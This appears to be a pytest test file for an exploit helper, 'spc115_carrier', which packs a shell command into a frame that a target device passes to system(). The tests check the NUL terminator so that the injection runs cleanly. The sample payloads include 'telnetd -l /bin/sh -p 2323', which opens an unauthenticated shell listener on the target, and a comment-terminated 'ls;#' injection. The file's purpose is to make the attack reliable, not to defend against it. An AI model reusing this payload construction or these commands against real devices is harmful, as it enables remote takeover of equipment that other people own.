"""SPC115 carrier — the resend command has to be a valid C string.

``frag1`` fills its data copy with ``A`` and used to paste the command over
it without a terminator. ``system()`` reads to the first NUL, so the filler
became part of the command and a plain ``telnetd -l /bin/sh -p 2323`` turned
into ``...2323AAAA…``. These tests pin the terminator.
"""
from __future__ import annotations

import pytest

c = pytest.importorskip("spc115_carrier")

CMD_OFF = c.RESEND_CMD_OFF - c.WPS_HDR_LEN


def _command_offset(frame: bytes, cmd: bytes) -> int:
    return frame.index(cmd)


def test_frag1_nul_terminates_a_plain_command():
    cmd = b"telnetd -l /bin/sh -p 2323"
    frame = c.frag1(1, command=cmd)
    idx = _command_offset(frame, cmd)
    assert frame[idx + len(cmd)] == 0


def test_frag1_nul_terminates_a_comment_terminated_command():
    cmd = b"ls;#"
    frame = c.frag1(1, command=cmd)
    idx = _command_offset(frame, cmd)
    assert frame[idx + len(cmd)] == 0


def test_frag1_accepts_the_longest_terminated_command():
    fits = b"x" * (c.FRAG1_DATA - CMD_OFF - 1)
    frame = c.frag1(1, command=fits)
    idx = _command_offset(frame, fits)
    assert frame[idx + len(fits)] == 0


def test_frag1_rejects_a_command_without_room_for_the_terminator():
    too_long = b"x" * (c.FRAG1_DATA - CMD_OFF)
    with pytest.raises(ValueError):
        c.frag1(1, command=too_long)
